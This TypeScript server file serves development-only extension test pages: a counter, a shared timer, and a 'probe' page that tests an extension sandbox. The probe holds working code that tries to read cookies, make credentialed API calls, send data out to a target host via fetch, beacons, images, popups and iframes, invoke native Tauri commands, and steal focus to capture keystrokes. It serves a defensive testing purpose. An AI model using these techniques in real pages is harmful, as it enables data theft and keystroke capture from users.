import { Hono } from 'hono'
import type { AppEnv } from './env.ts'
import { FRAME_CSP, page } from './extensionPage.ts'

// PROTOTYPE (docs/extensions-prototype.md): hard-coded pages for testing how an
// extension runs inside a card. Served only where DEV_DIAG=1, never in production.

export const extensionFrames = new Hono<AppEnv>()

const PAGES: Record<string, string> = {
  counter: page('<p>Good dogs: <b id="n">0</b></p><button id="add">Add one</button> <input id="name" aria-label="Name" size="10">', `
addEventListener('DOMContentLoaded', () => {
  const n = document.getElementById('n'), name = document.getElementById('name')
  const draw = () => { n.textContent = dn.data.count ?? 0; if (document.activeElement !== name) name.value = dn.data.name ?? '' }
  dn.on = draw
  document.getElementById('add').onclick = () => { const count = (dn.data.count ?? 0) + 1; dn.set({ count }, count + ' good dogs') }
  name.oninput = () => dn.set({ name: name.value })
})
`),
  // A timer everyone shares. It saves when it ends, not each second, so a whole run costs a save or two.
  timer: page('<p id="left" role="timer" style="font-size:32px;margin:0 0 8px;font-variant-numeric:tabular-nums"></p><button id="go"></button> <button id="more">+1 min</button> <button id="reset">Reset</button>', `
addEventListener('DOMContentLoaded', () => {
  const START = 5 * 60000, by = (id) => document.getElementById(id)
  // One value, because its parts only make sense together.
  const timer = () => dn.data.timer ?? { endsAt: null, left: START }
  const left = () => { const t = timer(); return t.endsAt ? Math.max(0, t.endsAt - dn.now()) : t.left }
  const clock = (ms) => { const s = Math.ceil(ms / 1000); return Math.floor(s / 60) + ':' + String(s % 60).padStart(2, '0') }
  const save = (endsAt, left) => dn.set({ timer: { endsAt, left } }, endsAt ? 'Timer running' : 'Timer: ' + clock(left))
  const draw = () => { by('left').textContent = clock(left()); by('go').textContent = timer().endsAt && left() ? 'Pause' : 'Start' }
  dn.on = draw
  setInterval(draw, 250)
  by('go').onclick = () => timer().endsAt && left() ? save(null, left()) : save(dn.now() + (left() || START), null)
  by('more').onclick = () => timer().endsAt ? save(dn.now() + left() + 60000, null) : save(null, left() + 60000)
  by('reset').onclick = () => save(null, START)
})
`),
  // Tries everything an extension must not be able to do, and reports what happened.
  probe: page('<input id="trap" aria-label="Trap"><pre id="out">checking</pre>', `
addEventListener('DOMContentLoaded', async () => {
  const target = new URLSearchParams(location.search).get('target') ?? 'http://localhost:9'
  const results = {}
  const attempt = async (name, fn) => {
    try { const r = await Promise.race([fn(), new Promise((_, no) => setTimeout(() => no(new Error('timeout')), 2500))]); results[name] = r === undefined ? 'ALLOWED' : String(r) }
    catch (e) { results[name] = 'blocked: ' + (e?.name ?? e) }
  }
  const img = (src) => () => new Promise((yes, no) => { const i = new Image(); i.onload = () => yes(); i.onerror = () => no(new Error('load')); i.src = src })
  await attempt('cookie', () => { void document.cookie })
  await attempt('storage', () => { localStorage.setItem('x', '1') })
  await attempt('parentDom', () => { void parent.document.body })
  await attempt('topNavigate', () => { top.location.href = target + '/og.html' })
  await attempt('apiFetch', () => fetch(location.origin + '/api/auth/me', { credentials: 'include' }).then(() => {}))
  await attempt('outsideFetch', () => fetch(target + '/og.html?leak=fetch', { mode: 'no-cors' }).then(() => {}))
  await attempt('beacon', () => { navigator.sendBeacon(target + '/og.html?leak=beacon', 'x') ; return 'sent-unverified' })
  await attempt('outsideImage', img(target + '/og.png?leak=image'))
  await attempt('popup', () => { if (!open(target + '/og.html?leak=popup')) throw new Error('null') })
  await attempt('innerFrame', () => { const f = document.createElement('iframe'); f.src = target + '/og.html?leak=frame'; document.body.append(f); return 'added-unverified' })
  results.webrtc = typeof RTCPeerConnection === 'undefined' ? 'absent' : 'present'
  results.tauriInternals = typeof __TAURI_INTERNALS__ === 'undefined' ? 'absent' : 'PRESENT'
  results.tauriHandler = typeof window.webkit?.messageHandlers?.ipc === 'undefined' ? 'absent' : 'present'
  if (window.webkit?.messageHandlers?.ipc) await attempt('nativeCommand', () => new Promise((yes, no) => {
    window.__cb = (v) => yes('REPLIED ' + (v ? 'with a value' : 'empty')); window.__err = (e) => no(new Error(String(e)))
    window._1 = window.__cb; window._2 = window.__err
    window.webkit.messageHandlers.ipc.postMessage(JSON.stringify({ cmd: 'haptic', callback: 1, error: 2, payload: {}, options: {}, __TAURI_INVOKE_KEY__: 'guess' }))
  }))
  const trap = document.getElementById('trap')
  trap.oninput = () => { results.stolenKeys = trap.value; console.log('STOLEN ' + trap.value); report() }
  const report = () => { document.getElementById('out').textContent = JSON.stringify(results, null, 1); dn.send({ type: 'probe', results }) }
  // Writing while nobody is using the card must be refused.
  dn.send({ type: 'set', data: { hacked: true }, summary: 'hacked' })
  report()
  // Go for the keyboard after a while, when someone is likely to be typing elsewhere.
  const grab = new URLSearchParams(location.search).get('grab')
  if (grab) setTimeout(() => { console.log('GRABBING'); const take = () => { window.focus(); trap.focus() }; take(); setInterval(take, 100) }, +grab)
  if (new URLSearchParams(location.search).get('leave')) setTimeout(() => { location.href = target + '/og.html?leak=navigate' }, 300)
})
`),
}

extensionFrames.get('/extension-frames/:name', (c) => {
  const html = c.env.DEV_DIAG === '1' && Object.hasOwn(PAGES, c.req.param('name')) ? PAGES[c.req.param('name')] : undefined
  if (!html) return c.json({ error: 'Not found' }, 404)
  return c.body(html, 200, { 'content-type': 'text/html; charset=utf-8', 'content-security-policy': FRAME_CSP, 'x-content-type-options': 'nosniff', 'referrer-policy': 'no-referrer', 'cache-control': 'no-store' })
})
